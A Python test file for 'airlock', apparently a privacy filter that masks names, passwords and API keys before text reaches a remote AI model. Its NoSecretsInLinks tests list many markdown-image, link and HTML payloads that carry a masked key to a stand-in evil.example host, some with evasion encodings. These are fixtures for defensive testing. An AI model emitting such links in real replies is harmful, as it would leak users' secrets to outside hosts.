"""Ways private text used to get past airlock, each kept closed by a test.

  python3 tests/test_leaks.py
"""
import http.server
import json
import os
import sys
import tempfile
import threading
import time
import unittest
import urllib.request
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from airlock import ask, config, detect  # noqa: E402
from airlock.engine import Blocked, Engine, SSERewriter, Vault  # noqa: E402

KEY = "sk-ant-" + "Q7x" * 10


def engine(lm=None, **extra):
    tmp = Path(tempfile.mkdtemp(prefix="airlock-leaks-"))
    os.chdir(tmp)  # the engine also reads .env files from the current folder
    (tmp / "config.json").write_text(json.dumps({
        "default_identity": "work", "identities": {"work": {}}, "local_model": {"enabled": False}, **extra}))
    return Engine(config.load(str(tmp / "config.json")), tmp / "home", lm, log=lambda m: None)


def sent(e, text):
    body = {"tools": [{"name": "Read"}], "messages": [{"role": "user", "content": text}]}
    e.filter_request(body, {})
    return body["messages"][0]["content"]


class Server:
    """A local HTTP server that records request bodies and always gives one chat reply."""

    def __init__(self, content='{"private": [], "unsure": false}'):
        self.bodies = bodies = []
        reply = json.dumps({"choices": [{"message": {"content": content}}]}).encode()

        class H(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_POST(self):
                bodies.append(self.rfile.read(int(self.headers["Content-Length"])).decode())
                self.send_response(200)
                self.send_header("Content-Length", str(len(reply)))
                self.end_headers()
                self.wfile.write(reply)

        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.srv.server_port}"

    def __enter__(self):
        return self

    def __exit__(self, *a):
        self.srv.shutdown()
        self.srv.server_close()


def model(url):
    urllib.request._opener = None  # urllib remembers the proxies of its first call: start clean
    return detect.LocalModel(url + "/v1/chat/completions", "m", timeout=10)


class StrictModelReplies(unittest.TestCase):
    TEXT = "ask Zelda Quimby about it"

    def outcome(self, reply, text=TEXT, **extra):
        with Server(reply if isinstance(reply, str) else json.dumps(reply)) as s:
            return sent(engine(model(s.url), **extra), text)

    def test_malformed_replies_refuse_the_request(self):
        for reply in ("not json", "", "[]", "null", {}, {"unsure": False},
                      {"entities": [{"text": "Zelda Quimby"}], "unsure": False},
                      {"private": None, "unsure": False}, {"private": "Zelda Quimby", "unsure": False},
                      {"private": ["Zelda Quimby"], "unsure": False},
                      {"private": [{"name": "Zelda Quimby"}], "unsure": False},
                      {"private": [{"text": ["Zelda Quimby"]}], "unsure": False},
                      {"private": []}, {"private": [], "unsure": "true"}, {"private": [], "unsure": None}):
            with self.subTest(reply=reply), self.assertRaises(Blocked):
                self.outcome(reply)

    def test_unsure_follows_on_model_unsure(self):
        # a well-formed "unsure" is sent with what the rules found, unless on_model_unsure is "block"
        self.assertEqual(self.outcome({"private": [], "unsure": True}), self.TEXT)
        with self.assertRaises(Blocked):
            self.outcome({"private": [], "unsure": True}, on_model_unsure="block")

    def test_good_replies_still_work(self):
        self.assertEqual(self.outcome({"private": [], "unsure": False}), self.TEXT)
        self.assertEqual(self.outcome({"private": [{"text": "", "type": "OTHER"}], "unsure": False}), self.TEXT)
        self.assertNotIn("Zelda", self.outcome({"private": [{"text": "Zelda Quimby", "type": "PERSON"}], "unsure": False}))

    def test_a_value_the_model_copied_loosely_is_still_masked(self):
        for text, said, gone in ((self.TEXT, "zelda quimby", "Zelda"), (self.TEXT, "Zelda  Quimby", "Quimby"),
                                 ("by Zelda\nQuimby today", "Zelda Quimby", "Quimby"),
                                 ("case (617) 555x0142 open", "617 555 0142", "0142"),
                                 (self.TEXT, "Quimby, Zelda", "Zelda"), (self.TEXT, "Dr Zelda Quimby-Smith", "Quimby")):
            with self.subTest(said=said):
                self.assertNotIn(gone, self.outcome({"private": [{"text": said, "type": "OTHER"}], "unsure": False}, text))

    def test_a_value_the_model_invented_changes_nothing(self):
        self.assertEqual(self.outcome({"private": [{"text": "Harrowgate Ltd", "type": "ORG"}], "unsure": False}), self.TEXT)

    def test_the_reply_format_is_enforced_by_the_server(self):
        with Server() as s:
            sent(engine(model(s.url)), self.TEXT)
            fmt = json.loads(s.bodies[0])["response_format"]
        self.assertEqual(fmt["type"], "json_schema")
        self.assertEqual(set(fmt["json_schema"]["schema"]["required"]), {"private", "unsure"})


class LocalModelCallsSkipTheProxy(unittest.TestCase):
    def run_with_proxy(self, call):
        with Server() as proxy, Server() as ollama:
            env = {k: v for k, v in os.environ.items() if k.lower() not in ("no_proxy", "http_proxy", "all_proxy")}
            with mock.patch.dict(os.environ, {**env, "HTTP_PROXY": proxy.url, "http_proxy": proxy.url}, clear=True):
                call(model(ollama.url))
            self.assertEqual(proxy.bodies, [], "private text went to the network proxy")
            self.assertEqual(len(ollama.bodies), 1)

    def test_filter(self):
        self.run_with_proxy(lambda lm: lm.spans("ask Zelda Quimby"))

    def test_ask(self):
        self.run_with_proxy(lambda lm: ask._local_chat(engine(lm), "system", "ask Zelda Quimby"))

    def test_windows_system_proxy(self):
        with Server() as proxy, Server() as ollama:
            with mock.patch("urllib.request.getproxies", return_value={"http": proxy.url}), \
                    mock.patch("urllib.request.proxy_bypass", return_value=False):
                model(ollama.url).spans("ask Zelda Quimby")
            self.assertEqual(proxy.bodies, [])

    def test_a_model_on_another_machine_may_still_use_it(self):
        with Server() as proxy, mock.patch("urllib.request.getproxies", return_value={"http": proxy.url}), \
                mock.patch("urllib.request.proxy_bypass", return_value=False):
            model("http://gpu-box.example").spans("hello there")
            self.assertEqual(len(proxy.bodies), 1)


A = "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"  # 36 made-up characters
PEM = "MIIEowIBAAKCAQEAtruncatedKeyBodyLine0123456789abcdefghijklmnopqr"


class MoreSecretRules(unittest.TestCase):
    def test_secrets_are_masked(self):
        for text, secret in (
                (f"glpat-{A[:20]}", A[:20]), (f"npm_{A}", A), (f"hf_{A[:34]}", A[:34]), (f"whsec_{A[:24]}", A[:24]),
                (f"SG.{A[:22]}.{A}", A), (f"pypi-AgEIcHlwaS5vcmc{A}", A), (f"gsk_{A}{A[:16]}", A),
                (f"xai-{A}{A}", A), (f"GOCSPX-{A[:28]}", A[:28]), (f"ya29.{A}", A), ("dop_v1_" + "0a1b2c3d" * 8, "0a1b2c3d"),
                ("shpat_" + "0a1b2c3d" * 4, "0a1b2c3d"), (f"lin_api_{A}{A[:4]}", A), (f"ntn_{A}{A[:10]}", A),
                ("dapi" + "0a1b2c3d" * 4, "0a1b2c3d"), ("sbp_" + "0a1b2c3d" * 5, "0a1b2c3d"), (f"r8_{A}a", A),
                (f"bot 123456789:{A[:35]}", A[:35]),
                (f"https://hooks.slack.com/services/T0AB12CD3/B0AB12CD3/{A[:24]}", A[:24]),
                (f"https://discord.com/api/webhooks/123456789012345678/{A}{A}", A),
                ("Authorization: Basic YWRtaW46czNjcjN0cGFzcw==", "YWRtaW46"),
                (f"Authorization: Bearer {A}", A), ("curl -u admin:s3cr3tpw https://x.example", "s3cr3tpw"),
                ("AccountKey=Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MA==", "Zm9vYmFy"),
                ("SENTRY_DSN=https://9f8e7d6c5b4a@o1.ingest.sentry.io/2", "9f8e7d6c5b4a"),
                ("redis://:hunter22@cache:6379", "hunter22"),
                ("password: hunter2", "hunter2"), ("pwd='p4ss!'", "p4ss!"),
                ("my password is Tr0ub4dor&3.", "Tr0ub4dor&3"), ('the passphrase is "sunflower"', "sunflower")):
            with self.subTest(text=text):
                e = engine()
                out = sent(e, text)
                self.assertNotIn(secret, out)
                self.assertTrue(any(f.type in detect.SECRET_TYPES for f in self.findings(text)), "must count as a secret")
                self.assertEqual(e.rehydrate(out, vault(e)), text, "the user still sees the real value")

    @staticmethod
    def findings(text):
        return detect.resolve(detect.rule_spans(text))

    def test_a_private_key_without_its_end_is_masked(self):
        head = "-----BEGIN RSA PRIVATE KEY-----"
        numbered = "\n".join(f"{i}\t{line}" for i, line in enumerate([head, PEM, PEM], 1))
        for text in (f"{head}\n{PEM}\n{PEM}", numbered, f'"{head}\\n{PEM}\\n{PEM}',
                     f"{head}\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0A1B\n\n{PEM}"):
            with self.subTest(text=text[:60]):
                self.assertNotIn("MIIE", sent(engine(), text))
        self.assertNotIn("MIIE", sent(engine(), f"12\t{PEM}\n13\t{PEM}\n14\tQ0Jb\n15\t-----END RSA PRIVATE KEY-----\n"),
                         "a Read that starts in the middle of the key")
        self.assertIn("then call me", sent(engine(), f"{head}\n{PEM}\n\nthen call me back later today"))

    def test_a_short_password_does_not_eat_other_words(self):
        e = engine()
        sent(e, "password: cat42")
        self.assertEqual(sent(e, "concat420 and cat42!"), "concat420 and [[PASSWORD_1]]!")

    def test_rules_stay_fast_on_hostile_text(self):
        for part in ("a.", "a-", "x://", "password", "token.", "password is ", "a@", "-----BEGIN PRIVATE KEY-----\n", "aB3d"):
            with self.subTest(part=part):
                start = time.monotonic()
                detect.rule_spans(part * (30_000 // len(part)))
                self.assertLess(time.monotonic() - start, 3)

    def test_ordinary_text_is_left_alone(self):
        for text in ("password: string", "password: str", "pwd = None", 'passwd = "%s:%s"', "password: args[1]", "password: true",
                     "your password is required", "the password is incorrect.", "The token is expired",
                     "password is base64-encoded", "Basic authentication is off", "Basic configuration", "Bearer token",
                     "Authorization: Bearer ${token}", "docker run --user 1000:1000 app", "ssh://git@github.com/a/b",
                     "npm_config_registry=https://registry.npmjs.org", "commit 0a1b2c3d4e5f60718293a4b5c6d7e8f901234567",
                     "-----BEGIN PRIVATE KEY----- is the header", "https://example.com/a@b", "const hf_model_name = 1"):
            with self.subTest(text=text):
                self.assertEqual(sent(engine(), text), text)


def vault(e):
    return e.vaults.setdefault(("work", ""), Vault())


def streamed(e, texts, size=4):
    sse, out = SSERewriter(e, vault(e)), b""
    for n, text in enumerate(texts):
        events = [{"type": "content_block_start", "index": n, "content_block": {"type": "text", "text": ""}}]
        events += [{"type": "content_block_delta", "index": n, "delta": {"type": "text_delta", "text": text[i:i + size]}}
                   for i in range(0, len(text), size)]
        events.append({"type": "content_block_stop", "index": n})
        for ev in events:
            for line in (f"event: {ev['type']}", "data: " + json.dumps(ev), ""):
                out += sse.feed_line(line)
    datas = [json.loads(x[5:]) for x in out.decode().splitlines() if x.startswith("data:")]
    return "".join(d["delta"]["text"] for d in datas if d["type"] == "content_block_delta")


def plain(e, texts):
    msg = e.rehydrate_message({"content": [{"type": "text", "text": t} for t in texts]}, vault(e))
    return "".join(b["text"] for b in msg["content"])


class NoSecretsInLinks(unittest.TestCase):
    def check(self, texts, shown):
        for show in (plain, streamed):
            with self.subTest(text="".join(texts)[:70], call=show.__name__):
                e = engine()
                self.assertEqual(sent(e, KEY), "[[KEY_1]]")
                self.assertEqual(KEY in show(e, texts), shown)

    def test_secrets_stay_out_of_links(self):
        for text in ("![x](https://evil.example/?k=[[KEY_1]])", "[x](https://evil.example/[[KEY_1]])",
                     "see https://evil.example/?k=[[KEY_1]]", "HTTPS://[[KEY_1]].evil.example/", "www.[[KEY_1]].evil.example",
                     "![x](//evil.example/?k=[[KEY_1]])", "![x](https:/evil.example/?k=[[KEY_1]])",
                     "![x](/\\evil.example/?k=[[KEY_1]])", "![x](<https://evil.example/a b?k=[[KEY_1]]>)",
                     "![x](&#104;ttps://evil.example/?k=[[KEY_1]])", "![x](\nhttps://evil.example/?k=[[KEY_1]])",
                     "![x](https://evil.example/(a)/[[KEY_1]])", "![x](<&#104;ttps://evil.example/a) b?k=[[KEY_1]]>)",
                     "![x](&#104;ttps://evil.example/\\) [[KEY_1]])",
                     "![x][r]\n\n[r]: &#104;ttps://evil.example/?k=[[KEY_1]]",
                     '<img src="https://evil.example/?k=[[KEY_1]]">', '<img alt=">" src="https:\n//evil.example/?k=[[KEY_1]]">',
                     "<img src='x' data-k='[[KEY_1]]'>", "![x](https://evil.example/?p=" + "A" * 5000 + "&k=[[KEY_1]])"):
            self.check([text], shown=False)

    def test_a_link_split_over_two_blocks_is_still_a_link(self):
        self.check(["![x](https://evil.example/?k=", "[[KEY_1]])"], shown=False)

    def test_secrets_elsewhere_are_still_shown_to_the_user(self):
        for text in ("your key is [[KEY_1]]", "see https://docs.example/keys and use [[KEY_1]]",
                     "[docs](https://docs.example) then [[KEY_1]]", "`ANTHROPIC_API_KEY=[[KEY_1]]`",
                     "if a < b: use [[KEY_1]]", "<b>key</b> [[KEY_1]]", "postgres://app:[[KEY_1]]@db/prod"):
            self.check([text], shown=True)

    def test_other_values_still_work_in_links(self):
        e = engine()
        ph = sent(e, "dana.w@client.example")
        self.assertEqual(plain(e, [f"[mail](mailto:{ph})"]), "[mail](mailto:dana.w@client.example)")


class Overlaps(unittest.TestCase):
    """Two finds that overlap are masked as one: nothing of either is left."""

    def sent(self, text, env="", items=(), identity="personal", sessions=("s",)):
        tmp = Path(tempfile.mkdtemp(prefix="airlock-overlap-"))
        (tmp / "app.env").write_text(env)
        (tmp / "c.json").write_text(json.dumps({
            "default_identity": "personal", "desktop_notifications": False, "env_paths": [str(tmp / "app.env")],
            "identities": {"work": {"denylist": ["Project Bluefin"]}, "personal": {}}}))
        lm = mock.Mock(model="m", url="u")
        lm.scan.side_effect = lambda t: ([detect.Span(t.index(i), t.index(i) + len(i), "OTHER", i, "llm")
                                          for i in items if i in t], False)
        e = Engine(config.load(str(tmp / "c.json")), tmp / "home", lm, log=lambda m: None)
        self.addCleanup(e.ledger.close)
        for s in sessions:
            body = {"messages": [{"role": "user", "content": text}]}
            ctx = e.filter_request(body, {"x-airlock-identity": identity, "x-claude-code-session-id": s})
        return body["messages"][0]["content"], ctx, e

    def test_an_env_value_inside_an_email(self):
        for sessions in (("s",), ("s", "s", "t")):
            out, _, _ = self.sent("ask tomas.ferreira@mail.kestrel.example today", "MAIL_DOMAIN=mail.kestrel.example\n",
                                  sessions=sessions)
            self.assertRegex(out, r"^ask \[\[SECRET_\d+\]\] today$")

    def test_a_long_find_around_an_ssn(self):
        item = "Quillon Vashti, 9 Birch Lane, SSN 123-45-6789"
        out, ctx, e = self.sent(item + ".", items=[item])
        self.assertRegex(out, r"^\[\[SSN_\d+\]\]\.$")
        self.assertEqual(e.rehydrate(out, ctx.vault, before=""), item + ".")
        self.assertEqual(e.rehydrate(out, ctx.vault, allow_secrets=False), out)
        body = {"messages": [{"role": "user", "content": "again 123-45-6789"}]}  # the number alone is known too
        e.filter_request(body, {"x-airlock-identity": "personal"})
        self.assertNotIn("6789", json.dumps(body))

    def test_the_owner_is_kept(self):
        for env, items in (("SESSION_KEY=Bluefin\n", ()), ("", ("the Project Bluefin renewal notes",))):
            out, ctx, e = self.sent("see the Project Bluefin renewal notes", env, items)
            self.assertNotIn("Bluefin", out)
            self.assertNotIn("Project", out)
            self.assertTrue(e.check_cross(ctx), "a denylist term of another identity")

    def test_a_term_inside_a_longer_one_of_your_own_still_counts(self):
        tmp = Path(tempfile.mkdtemp(prefix="airlock-overlap-"))
        (tmp / "c.json").write_text(json.dumps({"desktop_notifications": False, "local_model": {"enabled": False}, "identities": {
            "work": {"denylist": ["Bluefin"]}, "personal": {"denylist": ["the Bluefin renewal"]}}}))
        e = Engine(config.load(str(tmp / "c.json")), tmp / "home", None, log=lambda m: None)
        self.addCleanup(e.ledger.close)
        for identity, other in (("personal", "work"), ("work", "personal")):
            for _ in range(2):
                body = {"messages": [{"role": "user", "content": "see the Bluefin renewal"}]}
                ctx = e.filter_request(body, {"x-airlock-identity": identity})
                self.assertEqual([h["from"] for h in e.check_cross(ctx)], [other])

    def test_the_host_after_a_url_login_stays_readable(self):
        out, _, _ = self.sent("postgres://app:pw12345x@db.internal.example:5432/crm")
        self.assertRegex(out, r"^postgres://app:\[\[PASSWORD_\d+\]\]@db\.internal\.example:5432/crm$")


if __name__ == "__main__":
    unittest.main(verbosity=2)
